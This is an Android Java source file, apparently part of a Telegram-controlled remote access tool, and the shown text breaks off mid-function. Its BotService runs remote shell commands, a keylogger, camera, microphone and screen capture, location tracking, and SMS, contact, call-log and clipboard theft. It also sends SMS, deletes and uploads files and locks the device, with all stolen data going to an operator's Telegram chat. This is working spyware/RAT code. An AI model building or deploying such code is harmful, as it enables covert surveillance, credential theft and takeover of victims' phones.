package com.example.remotebot;

import android.app.*;
import android.app.admin.DevicePolicyManager;
import android.content.*;
import android.content.pm.*;
import android.hardware.Camera;
import android.location.*;
import android.media.AudioManager;
import android.media.MediaRecorder;
import android.media.projection.MediaProjectionManager;
import android.net.Uri;
import android.os.*;
import android.provider.MediaStore;
import android.provider.Settings;
import android.telephony.SmsManager;
import android.content.ClipboardManager;
import android.content.ClipData;
import android.provider.ContactsContract;
import android.database.Cursor;

import androidx.core.app.NotificationCompat;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.*;
import java.text.SimpleDateFormat;
import java.util.*;
import java.util.concurrent.*;

public class BotService extends Service {

    public static final String EXTRA_TOKEN = "token";
    public static final String EXTRA_CHAT = "chat";
    private static final int NOTIF_ID = 1001;
    private static final String CHANNEL_ID = "bot_channel";
    private static final String PREF = "bot_prefs";

    private static final String BTN_FILES    = "📁 Files";
    private static final String BTN_MEDIA    = "📷 Media";
    private static final String BTN_DEVICE   = "📱 Device";
    private static final String BTN_MESSAGES = "💬 Messages";
    private static final String BTN_CONTROL  = "🎯 Control";
    private static final String BTN_SYSTEM   = "⚙️ System";
    private static final String BTN_KEYLOG   = "🔑 Keylog";
    private static final String BTN_INFO     = "ℹ️ Info";
    private static final String BTN_BACK     = "🔙 Back";
    private static final String BTN_CLOSE    = "❌ Close";

    private static final String PREFIX_FOLDER = "📁 ";
    private static final String PREFIX_PIC    = "🖼️ ";

    private TelegramApi api;
    private String token;
    private long authorizedChat;
    private volatile boolean running = true;
    private MediaWatcher watcher;
    private ClipboardWatcher clipWatcher;
    private Scheduler scheduler;
    private final ExecutorService workers = Executors.newFixedThreadPool(4);

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
        scheduler = new Scheduler();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null) {
            token = intent.getStringExtra(EXTRA_TOKEN);
            authorizedChat = intent.getLongExtra(EXTRA_CHAT, 0);
            getSharedPreferences(PREF, MODE_PRIVATE).edit()
                    .putString("token", token)
                    .putLong("chat", authorizedChat)
                    .apply();
        } else {
            token = getSharedPreferences(PREF, MODE_PRIVATE).getString("token", null);
            authorizedChat = getSharedPreferences(PREF, MODE_PRIVATE).getLong("chat", 0);
        }
        if (token == null || token.isEmpty()) { stopSelf(); return START_NOT_STICKY; }

        api = new TelegramApi(token);
        startForeground(NOTIF_ID, buildNotification());

        watcher = new MediaWatcher(this, api, authorizedChat);
        watcher.start();
        clipWatcher = new ClipboardWatcher(this, api, authorizedChat);
        clipWatcher.start();

        new Thread(this::pollLoop, "telegram-poll").start();
        return START_STICKY;
    }

    private void pollLoop() {
        long offset = 0;
        int backoff = 1000;
        while (running) {
            try {
                JSONArray updates = api.getUpdates(offset, 25);
                backoff = 1000;
                if (updates != null) {
                    for (int i = 0; i < updates.length(); i++) {
                        JSONObject u = updates.getJSONObject(i);
                        long updateId = u.getLong("update_id");
                        if (updateId >= offset) offset = updateId + 1;
                        handleUpdate(u);
                    }
                }
            } catch (Exception e) {
                try { Thread.sleep(backoff); } catch (InterruptedException ignored) {}
                backoff = Math.min(backoff * 2, 30000);
            }
        }
    }

    private void handleUpdate(JSONObject update) {
        try {
            JSONObject msg = update.optJSONObject("message");
            if (msg == null) return;
            long chatId = msg.getJSONObject("chat").getLong("id");
            if (!isAuthorized(chatId)) return;

            if (msg.has("document")) {
                JSONObject doc = msg.getJSONObject("document");
                String fileId = doc.getString("file_id");
                String caption = msg.optString("caption", "");
                workers.submit(() -> handleIncomingFile(chatId, fileId, caption));
                return;
            }
            if (!msg.has("text")) return;
            String text = msg.getString("text").trim();
            if (text.isEmpty()) return;
            workers.submit(() -> executeCommand(chatId, text));
        } catch (Exception ignored) {}
    }

    private boolean isAuthorized(long chatId) {
        if (chatId == authorizedChat) return true;
        String extra = getSharedPreferences(PREF, MODE_PRIVATE).getString("extra_chats", "");
        if (extra.isEmpty()) return false;
        for (String s : extra.split(",")) {
            try { if (Long.parseLong(s.trim()) == chatId) return true; }
            catch (Exception ignored) {}
        }
        return false;
    }

    // ==================== MENU ====================

    private void showMainMenu(long chatId) {
        try {
            JSONArray rows = new JSONArray();
            rows.put(new JSONArray()
                    .put(new JSONObject().put("text", BTN_FILES))
                    .put(new JSONObject().put("text", BTN_MEDIA)));
            rows.put(new JSONArray()
                    .put(new JSONObject().put("text", BTN_DEVICE))
                    .put(new JSONObject().put("text", BTN_MESSAGES)));
            rows.put(new JSONArray()
                    .put(new JSONObject().put("text", BTN_CONTROL))
                    .put(new JSONObject().put("text", BTN_SYSTEM)));
            rows.put(new JSONArray()
                    .put(new JSONObject().put("text", BTN_KEYLOG))
                    .put(new JSONObject().put("text", BTN_INFO)));
            rows.put(new JSONArray().put(new JSONObject().put("text", BTN_CLOSE)));

            JSONObject kb = new JSONObject();
            kb.put("keyboard", rows);
            kb.put("resize_keyboard", true);
            api.sendMessageWithKeyboard(chatId,
                    "📋 Main Menu — tap a category.\n"
                  + "Commands that need arguments: tap then type the full line.",
                    kb.toString());
        } catch (Exception ignored) {}
    }

    private void showSubMenu(long chatId, String title, String[][] buttons) {
        try {
            JSONArray rows = new JSONArray();
            for (String[] row : buttons) {
                JSONArray r = new JSONArray();
                for (String b : row) r.put(new JSONObject().put("text", b));
                rows.put(r);
            }
            rows.put(new JSONArray().put(new JSONObject().put("text", BTN_BACK)));
            rows.put(new JSONArray().put(new JSONObject().put("text", BTN_CLOSE)));

            JSONObject kb = new JSONObject();
            kb.put("keyboard", rows);
            kb.put("resize_keyboard", true);
            api.sendMessageWithKeyboard(chatId, title, kb.toString());
        } catch (Exception ignored) {}
    }

    private void hideMenu(long chatId) {
        try {
            JSONObject kb = new JSONObject();
            kb.put("remove_keyboard", true);
            api.sendMessageWithKeyboard(chatId, "✅ Menu closed. Type /menu to open again.",
                    kb.toString());
        } catch (Exception ignored) {}
    }

    private boolean handleMenuButton(long chatId, String text) {
        if (text.startsWith(PREFIX_FOLDER)) {
            String rel = text.substring(PREFIX_FOLDER.length());
            workers.submit(() -> showFolder(chatId, rel));
            return true;
        }
        if (text.startsWith(PREFIX_PIC)) {
            String path = text.substring(PREFIX_PIC.length());
            workers.submit(() -> sendOnePic(chatId, path));
            return true;
        }

        switch (text) {
            case BTN_CLOSE:
                hideMenu(chatId);
                return true;
            case BTN_BACK:
                showMainMenu(chatId);
                return true;
            case BTN_FILES:
                showSubMenu(chatId, "📁 Files", new String[][]{
                        {"/ls", "/ls /sdcard/DCIM"},
                        {"/get", "/find"},
                        {"/rm", "/mv"},
                        {"/mkdir", "/sh"},
                        {"/shbg"}});
                return true;
            case BTN_MEDIA:
                showSubMenu(chatId, "📷 Media", new String[][]{
                        {"/gallery", "/gallerylatest"},
                        {"/photo", "/screenshot"},
                        {"/screenrec 10", "/record 10"}});
                return true;
            case BTN_DEVICE:
                showSubMenu(chatId, "📱 Device", new String[][]{
                        {"/location", "/info"},
                        {"/battery", "/wifi"},
                        {"/netscan", "/apps"},
                        {"/running", "/apk"}});
                return true;
            case BTN_MESSAGES:
                showSubMenu(chatId, "💬 Messages", new String[][]{
                        {"/sms", "/contacts"},
                        {"/calllog", "/sms_send"},
                        {"/clip", "/getclip"}});
                return true;
            case BTN_CONTROL:
                showSubMenu(chatId, "🎯 Control", new String[][]{
                        {"/lock", "/vibrate 500"},
                        {"/vol 50", "/bright 128"},
                        {"/open", "/launch"},
                        {"/reboot", "/uninstall"}});
                return true;
            case BTN_SYSTEM:
                showSubMenu(chatId, "⚙️ System", new String[][]{
                        {"/ping", "/at 23:00 /battery"},
                        {"/addchat", "/stop"}});
                return true;
            case BTN_KEYLOG:
                showSubMenu(chatId, "🔑 Keylog", new String[][]{
                        {"/keylog on", "/keylog off"},
                        {"/keylog now", "/keylog file"},
                        {"/keylog status"}});
                return true;
            case BTN_INFO:
                showSubMenu(chatId, "ℹ️ Info", new String[][]{
                        {"/info", "/battery"},
                        {"/wifi", "/ping"}});
                return true;
        }
        return false;
    }

    // ==================== GALLERY BROWSER ====================

    private void showGalleryRoots(long chatId) {
        workers.submit(() -> {
            File root = Environment.getExternalStorageDirectory();
            File[] dirs = root.listFiles();
            if (dirs == null) { api.sendMessage(chatId, "Storage unreadable"); return; }
            List<String> folders = new ArrayList<>();
            for (File f : dirs) {
                if (f.isDirectory() && !f.getName().startsWith(".")) {
                    if (countImages(f, 2) > 0 || hasSubdirsWithImages(f, 2)) {
                        folders.add(f.getName());
                    }
                }
            }
            Collections.sort(folders);
            if (folders.isEmpty()) {
                api.sendMessage(chatId, "No image folders found.");
                return;
            }
            showFolderList(chatId, root.getAbsolutePath(), folders);
        });
    }

    private boolean hasSubdirsWithImages(File dir, int depth) {
        if (depth <= 0) return false;
        File[] kids = dir.listFiles();
        if (kids == null) return false;
        for (File f : kids) {
            if (f.isDirectory() && !f.getName().startsWith(".")) {
                if (countImages(f, 1) > 0) return true;
                if (hasSubdirsWithImages(f, depth - 1)) return true;
            }
        }
        return false;
    }

    private int countImages(File dir, int maxDepth) {
        int c = 0;
        File[] kids = dir.listFiles();
        if (kids == null) return 0;
        for (File f : kids) {
            if (f.isFile() && isImageFile(f.getName())) c++;
            else if (f.isDirectory() && maxDepth > 0 && !f.getName().startsWith(".")) {
                c += countImages(f, maxDepth - 1);
            }
        }
        return c;
    }

    private boolean isImageFile(String name) {
        String l = name.toLowerCase(Locale.ROOT);
        return l.endsWith(".jpg") || l.endsWith(".jpeg") || l.endsWith(".png")
                || l.endsWith(".webp") || l.endsWith(".heic") || l.endsWith(".bmp")
                || l.endsWith(".gif");
    }

    private void showFolderList(long chatId, String dirPath, List<String> names) {
        try {
            JSONArray rows = new JSONArray();
            JSONArray cur = new JSONArray();
            for (String name : names) {
                cur.put(new JSONObject().put("text", PREFIX_FOLDER + name));
                if (cur.length() == 2) { rows.put(cur); cur = new JSONArray(); }
            }
            if (cur.length() > 0) rows.put(cur);
            rows.put(new JSONArray().put(new JSONObject().put("text", BTN_BACK)));
            rows.put(new JSONArray().put(new JSONObject().put("text", BTN_CLOSE)));

            JSONObject kb = new JSONObject();
            kb.put("keyboard", rows);
            kb.put("resize_keyboard", true);

            String title = "📂 " + dirPath + "\n" + names.size() + " folder(s):";
            api.sendMessageWithKeyboard(chatId, title, kb.toString());
        } catch (Exception e) {
            api.sendMessage(chatId, "folder list err: " + e.getMessage());
        }
    }

    private void showFolder(long chatId, String relName) {
        File dir = new File(Environment.getExternalStorageDirectory(), relName);
        if (!dir.exists() || !dir.isDirectory()) {
            api.sendMessage(chatId, "Not a folder: " + relName);
            return;
        }
        File[] kids = dir.listFiles();
        if (kids == null) { api.sendMessage(chatId, "Unreadable: " + relName); return; }

        List<String> subFolders = new ArrayList<>();
        List<String> images = new ArrayList<>();
        for (File f : kids) {
            if (f.isDirectory() && !f.getName().startsWith(".")) {
                if (countImages(f, 2) > 0 || hasSubdirsWithImages(f, 2)) {
                    subFolders.add(f.getName());
                }
            } else if (f.isFile() && isImageFile(f.getName())) {
                images.add(f.getName());
            }
        }
        Collections.sort(subFolders);
        Collections.sort(images);

        if (subFolders.isEmpty() && images.isEmpty()) {
            api.sendMessage(chatId, "Empty: " + relName);
            return;
        }

        showFolderContents(chatId, dir.getAbsolutePath(), relName, subFolders, images);
    }

    private void showFolderContents(long chatId, String absPath, String relName,
                                    List<String> subFolders, List<String> images) {
        try {
            JSONArray rows = new JSONArray();
            List<String> items = new ArrayList<>();

            if (!subFolders.isEmpty()) {
                for (String sf : subFolders) items.add(PREFIX_FOLDER + relName + "/" + sf);
            }
            if (!images.isEmpty()) {
                int shown = Math.min(images.size(), 20);
                for (int i = 0; i < shown; i++) {
                    items.add(PREFIX_PIC + absPath + "/" + images.get(i));
                }
                if (images.size() > shown) {
                    items.add("...and " + (images.size() - shown) + " more (use /get or /ls)");
                }
            }

            JSONArray cur = new JSONArray();
            for (String it : items) {
                cur.put(new JSONObject().put("text", it));
                if (cur.length() == 1) { rows.put(cur); cur = new JSONArray(); }
            }
            if (cur.length() > 0) rows.put(cur);
            rows.put(new JSONArray().put(new JSONObject().put("text", BTN_BACK)));
            rows.put(new JSONArray().put(new JSONObject().put("text", BTN_CLOSE)));

            JSONObject kb = new JSONObject();
            kb.put("keyboard", rows);
            kb.put("resize_keyboard", true);

            String title = "📂 " + relName + "\n"
                    + subFolders.size() + " folder(s), " + images.size() + " image(s):";
            api.sendMessageWithKeyboard(chatId, title, kb.toString());
        } catch (Exception e) {
            api.sendMessage(chatId, "folder show err: " + e.getMessage());
        }
    }

    private void sendOnePic(long chatId, String absPath) {
        File f = new File(absPath);
        if (!f.exists()) { api.sendMessage(chatId, "Not found: " + absPath); return; }
        api.sendPhoto(chatId, f, "photo: " + f.getName());
    }

    // ==================== COMMAND DISPATCH ====================

    private void executeCommand(long chatId, String text) {
        try {
            if (handleMenuButton(chatId, text)) return;

            String[] parts = text.split("\\s+", 2);
            String cmd = parts[0].toLowerCase(Locale.ROOT);
            String arg = parts.length > 1 ? parts[1] : "";

            switch (cmd) {
                case "/start": case "/help":
                    showMainMenu(chatId);
                    api.sendMessage(chatId, helpText());
                    break;
                case "/menu":
                    showMainMenu(chatId);
                    break;
                case "/sh": case "/exec":
                    api.sendMessage(chatId, runShell(arg)); break;
                case "/shbg":
                    Runtime.getRuntime().exec(new String[]{"sh", "-c", arg});
                    api.sendMessage(chatId, "started bg"); break;
                case "/ls":
                    api.sendMessage(chatId, listDir(arg.isEmpty() ? "/sdcard" : arg)); break;
                case "/get":
                    if (arg.isEmpty()) { api.sendMessage(chatId, "Usage: /get <path>"); break; }
                    File f = new File(arg);
                    if (!f.exists()) { api.sendMessage(chatId, "Not found"); break; }
                    if (f.length() > 50_000_000) { api.sendMessage(chatId, "Too large"); break; }
                    api.sendDocument(chatId, f, "file: " + f.getName()); break;
                case "/rm":
                    if (arg.isEmpty()) { api.sendMessage(chatId, "Usage: /rm <path>"); break; }
                    api.sendMessage(chatId, deleteRecursive(new File(arg)) ? "deleted" : "failed"); break;
                case "/mv":
                    String[] mv = arg.split("\\|", 2);
                    if (mv.length < 2) { api.sendMessage(chatId, "Usage: /mv <from>|<to>"); break; }
                    api.sendMessage(chatId,
                            new File(mv[0].trim()).renameTo(new File(mv[1].trim())) ? "moved" : "failed");
                    break;
                case "/mkdir":
                    api.sendMessage(chatId, new File(arg).mkdirs() ? "created" : "failed"); break;
                case "/find":
                    workers.submit(() -> api.sendMessage(chatId, findFiles(arg))); break;
                case "/screenshot":
                    api.sendMessage(chatId, "screencap needs root; requesting screen capture (1s video)...");
                    requestScreenRecord(chatId, 1);
                    break;
                case "/photo": case "/camera":
                    workers.submit(() -> captureCamera(chatId)); break;
                case "/screenrec": {
                    int secsTmp = 10;
                    try { secsTmp = Integer.parseInt(arg.trim()); } catch (Exception ignored) {}
                    final int secs = secsTmp;
                    requestScreenRecord(chatId, secs);
                    break;
                }
                case "/record": {
                    int rsecsTmp = 10;
                    try { rsecsTmp = Integer.parseInt(arg.trim()); } catch (Exception ignored) {}
                    final int rsecs = rsecsTmp;
                    workers.submit(() -> recordAudio(chatId, rsecs));
                    break;
                }
                case "/location":
                    workers.submit(() -> sendLocation(chatId)); break;
                case "/clip":
                    if (arg.isEmpty()) { api.sendMessage(chatId, "Usage: /clip <text>"); break; }
                    setClipboard(arg); api.sendMessage(chatId, "Clipboard set."); break;
                case "/getclip":
                    api.sendMessage(chatId, getClipboard()); break;
                case "/sms":
                    api.sendMessage(chatId, listSms()); break;
                case "/contacts":
                    api.sendMessage(chatId, listContacts()); break;
                case "/calllog":
                    api.sendMessage(chatId, listCallLog()); break;
                case "/gallery":
                    showGalleryRoots(chatId); break;
                case "/gallerylatest":
                    workers.submit(() -> sendGallery(chatId, 1)); break;
                case "/apps":
                    api.sendMessage(chatId, listApps()); break;
                case "/running":
                    api.sendMessage(chatId, runningApps()); break;
                case "/apk":
                    workers.submit(() -> extractApk(chatId, arg)); break;
                case "/info":
                    api.sendMessage(chatId, deviceInfo()); break;
                case "/battery":
                    api.sendMessage(chatId, batteryInfo()); break;
                case "/wifi":
                    api.sendMessage(chatId, wifiInfo()); break;
                case "/netscan":
                    workers.submit(() -> api.sendMessage(chatId, NetScanner.scanLan())); break;
                case "/vol":
                    setVolume(arg); api.sendMessage(chatId, "vol set"); break;
                case "/bright":
                    setBrightness(arg); api.sendMessage(chatId, "brightness set"); break;
                case "/lock":
                    lockScreen(chatId); break;
                case "/vibrate":
                    int ms = 500; try { ms = Integer.parseInt(arg.trim()); } catch (Exception ignored) {}
                    Vibrator v = (Vibrator) getSystemService(VIBRATOR_SERVICE);
                    if (v != null) { v.vibrate(ms); api.sendMessage(chatId, "vibrated"); }
                    break;
                case "/open":
                    openUrl(arg); api.sendMessage(chatId, "opened"); break;
                case "/launch":
                    launchApp(arg); api.sendMessage(chatId, "launched"); break;
                case "/ping":
                    api.sendMessage(chatId, "pong " + System.currentTimeMillis()); break;
                case "/keylog":
                    handleKeylog(chatId, arg); break;
                case "/at":
                    handleAt(chatId, arg); break;
                case "/addchat":
                    addExtraChat(arg); api.sendMessage(chatId, "added: " + arg); break;
                case "/uninstall":
                    workers.submit(() -> uninstallSelf(chatId)); break;
                case "/sms_send":
                    sendSms(arg); api.sendMessage(chatId, "SMS sent."); break;
                case "/reboot":
                    api.sendMessage(chatId, "Rebooting..."); reboot(); break;
                case "/stop":
                    api.sendMessage(chatId, "stopping"); running = false; stopSelf(); break;
                default:
                    api.sendMessage(chatId, "Unknown. /menu");
            }
        } catch (Exception e) {
            api.sendMessage(chatId, "Error: " + e.getMessage());
        }
    }

    private String helpText() {
        return "/menu                open button menu\n"
             + "/sh <cmd>            shell\n"
             + "/shbg <cmd>          background shell\n"
             + "/ls [dir]            list dir\n"
             + "/get <path>          download file\n"
             + "/rm <path>           delete file/dir\n"
             + "/mv <a>|<b>          move/rename\n"
             + "/mkdir <path>        create dir\n"
             + "/find <pattern>      search files\n"
             + "/gallery             browse folders → images\n"
             + "/gallerylatest       newest photo\n"
             + "/photo               camera\n"
             + "/screenshot          screen (via 1s record)\n"
             + "/screenrec <sec>     record screen video\n"
             + "/record <sec>        record mic audio\n"
             + "/location            GPS location\n"
             + "/clip <text>         set clipboard\n"
             + "/getclip             read clipboard\n"
             + "/sms                 list SMS\n"
             + "/contacts            list contacts\n"
             + "/calllog             list call log\n"
             + "/sms_send <n>|<t>    send SMS\n"
             + "/apps                installed apps\n"
             + "/running             running apps\n"
             + "/apk <package>       extract APK\n"
             + "/keylog on|off|now|status|file   keylogger\n"
             + "/at HH:MM <cmd>      schedule command\n"
             + "/vol <0-100>         set volume\n"
             + "/bright <0-255>      set brightness\n"
             + "/lock                lock screen\n"
             + "/vibrate <ms>        vibrate\n"
             + "/open <url>          open URL\n"
             + "/launch <pkg>        launch app\n"
             + "/netscan             scan LAN\n"
             + "/wifi                wifi info\n"
             + "/battery             battery info\n"
             + "/info                device info\n"
             + "/ping                pong\n"
             + "/addchat <id>        whitelist extra chat\n"
             + "/uninstall           uninstall app\n"
             + "/reboot              reboot\n"
             + "/stop                stop service";
    }

    private boolean deleteRecursive(File f) {
        if (f.isDirectory()) {
            File[] kids = f.listFiles();
            if (kids != null) for (File k : kids) deleteRecursive(k);
        }
        return f.delete();
    }

    private String findFiles(String pattern) {
        if (pattern.isEmpty()) return "Usage: /find <name>";
        StringBuilder sb = new StringBuilder();
        walk(Environment.getExternalStorageDirectory(), pattern.toLowerCase(Locale.ROOT), sb, 0);
        return sb.length() > 0 ? sb.toString() : "none";
    }

    private void walk(File dir, String pat, StringBuilder sb, int depth) {
        if (depth > 6 || sb.length() > 3000) return;
        File[] kids = dir.listFiles();
        if (kids == null) return;
        for (File f : kids) {
            if (f.getName().toLowerCase(Locale.ROOT).contains(pat)) {
                sb.append(f.getAbsolutePath()).append("\n");
                if (sb.length() > 3000) return;
            }
            if (f.isDirectory() && !f.getName().startsWith(".")) walk(f, pat, sb, depth + 1);
        }
    }

    private void handleKeylog(long chatId, String arg) {
        String a = arg.trim().toLowerCase(Locale.ROOT);
        if (a.equals("on")) {
            KeylogService.enabled = true;
            try {
                Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); startActivity(i);
            } catch (Exception ignored) {}
            api.sendMessage(chatId, "Keylogger ON.");
        } else if (a.equals("off")) {
            KeylogService.enabled = false;
            api.sendMessage(chatId, "Keylogger OFF.");
        } else if (a.equals("now") || a.equals("dump")) {
            api.sendMessage(chatId, KeylogService.drain());
        } else if (a.equals("file")) {
            File out = KeylogService.dumpToFile(this);
            if (out != null) api.sendDocument(chatId, out, "keylog dump");
            else api.sendMessage(chatId, "dump failed");
        } else if (a.equals("status")) {
            api.sendMessage(chatId, "enabled=" + KeylogService.enabled
                    + " buffered=" + KeylogService.size());
        } else api.sendMessage(chatId, "Usage: /keylog on|off|now|status|file");
    }

    private void handleAt(long chatId, String arg) {
        String[] p = arg.split("\\s+", 2);
        if (p.length < 2) { api.sendMessage(chatId, "Usage: /at HH:MM <cmd>"); return; }
        scheduler.scheduleAt(p[0], () -> executeCommand(chatId, p[1]));
        api.sendMessage(chatId, "scheduled at " + p[0]);
    }

    private void addExtraChat(String arg) {
        String cur = getSharedPreferences(PREF, MODE_PRIVATE).getString("extra_chats", "");
        String next = cur.isEmpty() ? arg : cur + "," + arg;
        getSharedPreferences(PREF, MODE_PRIVATE).edit().putString("extra_chats", next).apply();
    }

    private void requestScreenRecord(long chatId, int seconds) {
        try {
            getSharedPreferences(PREF, MODE_PRIVATE).edit()
                    .putLong("pending_rec_chat", chatId)
                    .putInt("pending_rec_secs", seconds)
                    .apply();
            Intent i = new Intent(this, ScreenCaptureActivity.class);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
            api.sendMessage(chatId, "Approve screen capture dialog. Recording starts after Allow "
                    + "(" + seconds + "s).");
        } catch (Exception e) {
            api.sendMessage(chatId, "ScreenRec error: " + e.getMessage());
        }
    }

    private void recordAudio(long chatId, int seconds) {
        MediaRecorder rec = null;
        try {
            File dir = getExternalFilesDir(Environment.DIRECTORY_MUSIC);
            File out = new File(dir, "audio_" + System.currentTimeMillis() + ".m4a");
            rec = new MediaRecorder();
            rec.setAudioSource(MediaRecorder.AudioSource.MIC);
            rec.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
            rec.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
            rec.setOutputFile(out.getAbsolutePath());
            rec.prepare();
            rec.start();
            Thread.sleep(seconds * 1000L);
            rec.stop(); rec.release();
            api.sendAudio(chatId, out, "audio " + seconds + "s");
        } catch (Exception e) {
            api.sendMessage(chatId, "Audio rec error: " + e.getMessage());
            try { if (rec != null) rec.release(); } catch (Exception ignored) {}
        }
    }

    private String listApps() {
        try {
            PackageManager pm = getPackageManager();
            List<ApplicationInfo> apps = pm.getInstalledApplications(0);
            StringBuilder sb = new StringBuilder();
            for (ApplicationInfo a : apps) {
                sb.append(a.packageName).append(" - ")
                  .append(pm.getApplicationLabel(a)).append("\n");
                if (sb.length() > 3000) break;
            }
            return sb.toString();
        } catch (Exception e) { return "err " + e.getMessage(); }
    }

    private String runningApps() {
        try {
            ActivityManager am = (ActivityManager) getSystemService(ACTIVITY_SERVICE);
            List<ActivityManager.RunningAppProcessInfo> ps = am.getRunningAppProcesses();
            StringBuilder sb = new StringBuilder();
            if (ps != null) for (ActivityManager.RunningAppProcessInfo p : ps)
                sb.append(p.processName).append("\n");
            return sb.length() > 0 ? sb.toString() : "none";
        } catch (Exception e) { return "err " + e.getMessage(); }
    }

    private void extractApk(long chatId, String pkg) {
        try {
            ApplicationInfo ai = getPackageManager().getApplicationInfo(pkg.trim(), 0);
            File src = new File(ai.sourceDir);
            File dst = new File(getExternalFilesDir(null), pkg + ".apk");
            try (InputStream in = new FileInputStream(src);
                 OutputStream out = new FileOutputStream(dst)) {
                byte[] buf = new byte[8192]; int n;
                while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
            }
            api.sendDocument(chatId, dst, "APK " + pkg);
        } catch (Exception e) { api.sendMessage(chatId, "APK err: " + e.getMessage()); }
    }

    private void setVolume(String arg) {
        try {
            int pct = Integer.parseInt(arg.trim());
            AudioManager am = (AudioManager) getSystemService(AUDIO_SERVICE);
            if (am != null) {
                int max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                am.setStreamVolume(AudioManager.STREAM_MUSIC, max * pct / 100, 0);
            }
        } catch (Exception ignored) {}
    }

    private void setBrightness(String arg) {
        try {
            int v = Integer.parseInt(arg.trim());
            Settings.System.putInt(getContentResolver(),
                    Settings.System.SCREEN_BRIGHTNESS, Math.min(255, Math.max(0, v)));
        } catch (Exception ignored) {}
    }

    private void lockScreen(long chatId) {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, AdminReceiver.class);
            if (dpm != null && dpm.isAdminActive(admin)) {
                dpm.lockNow();
                api.sendMessage(chatId, "locked");
            } else {
                api.sendMessage(chatId, "device admin not active — enabling");
                Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(i);
            }
        } catch (Exception e) { api.sendMessage(chatId, "lock err " + e.getMessage()); }
    }

    private void openUrl(String url) {
        try {
            Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
        } catch (Exception ignored) {}
    }

    private void launchApp(String pkg) {
        try {
            Intent i = getPackageManager().getLaunchIntentForPackage(pkg.trim());
            if (i != null) { i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); startActivity(i); }
        } catch (Exception ignored) {}
    }

    private void handleIncomingFile(long chatId, String fileId, String caption) {
        try {
            File dir = new File(getExternalFilesDir(null), "uploads");
            if (!dir.exists()) dir.mkdirs();
            File downloaded = api.downloadFile(fileId, dir);
            String dest = caption.trim();
            File finalFile = dest.isEmpty() ? downloaded : new File(dest);
            if (!dest.isEmpty()) {
                try (InputStream in = new FileInputStream(downloaded);
                     OutputStream out = new FileOutputStream(finalFile)) {
                    byte[] buf = new byte[8192]; int n;
                    while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
                }
                downloaded.delete();
            }
            api.sendMessage(chatId, "Uploaded: " + finalFile.getAbsolutePath()
                    + " (" + finalFile.length() + " bytes)");
        } catch (Exception e) { api.sendMessage(chatId, "upload err " + e.getMessage()); }
    }

    private String runShell(String command) {
        if (command.isEmpty()) return "Usage: /sh <command>";
        try {
            java.lang.Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", command});
            ByteArrayOutputStream outBuf = new ByteArrayOutputStream();
            ByteArrayOutputStream errBuf = new ByteArrayOutputStream();
            Thread t1 = new Thread(() -> pump(p.getInputStream(), outBuf));
            Thread t2 = new Thread(() -> pump(p.getErrorStream(), errBuf));
            t1.start(); t2.start();
            int code = p.waitFor();
            t1.join(5000); t2.join(5000);
            String out = outBuf.toString("UTF-8").trim();
            String err = errBuf.toString("UTF-8").trim();
            StringBuilder sb = new StringBuilder();
            if (!out.isEmpty()) sb.append(out).append("\n");
            if (!err.isEmpty()) sb.append("[stderr] ").append(err).append("\n");
            sb.append("[exit ").append(code).append("]");
            return sb.toString();
        } catch (Exception e) { return "Shell error: " + e.getMessage(); }
    }

    private void pump(InputStream in, ByteArrayOutputStream out) {
        try (InputStream s = in) {
            byte[] buf = new byte[4096]; int n;
            while ((n = s.read(buf)) > 0) out.write(buf, 0, n);
        } catch (IOException ignored) {}
    }

    private String listDir(String path) {
        File dir = new File(path);
        if (!dir.exists() || !dir.isDirectory()) return "Not dir: " + path;
        File[] files = dir.listFiles();
        if (files == null) return "Unreadable";
        StringBuilder sb = new StringBuilder("Listing " + path + ":\n");
        for (File f : files) {
            sb.append(f.isDirectory() ? "d " : "- ")
              .append(String.format(Locale.ROOT, "%10d ", f.length()))
              .append(f.getName()).append("\n");
        }
        return sb.toString();
    }

    @SuppressWarnings("deprecation")
    private void captureCamera(long chatId) {
        Camera camera = null;
        try {
            camera = Camera.open();
            File dir = getExternalFilesDir(Environment.DIRECTORY_PICTURES);
            if (dir == null) dir = getFilesDir();
            final File out = new File(dir, "cam_" + System.currentTimeMillis() + ".jpg");
            final CountDownLatch latch = new CountDownLatch(1);

            Camera.PictureCallback jpegCb = (data, cam) -> {
                try (FileOutputStream fos = new FileOutputStream(out)) { fos.write(data); }
                catch (IOException ignored) {}
                latch.countDown();
            };

            camera.setPreviewCallback(null);
            camera.startPreview();
            Thread.sleep(300);
            camera.takePicture(null, null, jpegCb);
            latch.await(15, TimeUnit.SECONDS);
            try { camera.stopPreview(); } catch (Exception ignored) {}
            camera.release(); camera = null;
            if (out.exists() && out.length() > 0) api.sendPhoto(chatId, out, "camera");
            else api.sendMessage(chatId, "camera failed");
        } catch (Exception e) {
            if (camera != null) try { camera.release(); } catch (Exception ignored) {}
            api.sendMessage(chatId, "cam err " + e.getMessage());
        }
    }

    private void sendLocation(long chatId) {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            if (lm == null) { api.sendMessage(chatId, "no loc svc"); return; }
            if (checkSelfPermission(android.Manifest.permission.ACCESS_FINE_LOCATION)
                    != PackageManager.PERMISSION_GRANTED) {
                api.sendMessage(chatId, "location perm missing"); return;
            }
            Location best = null;
            for (String provider : lm.getProviders(true)) {
                Location l = lm.getLastKnownLocation(provider);
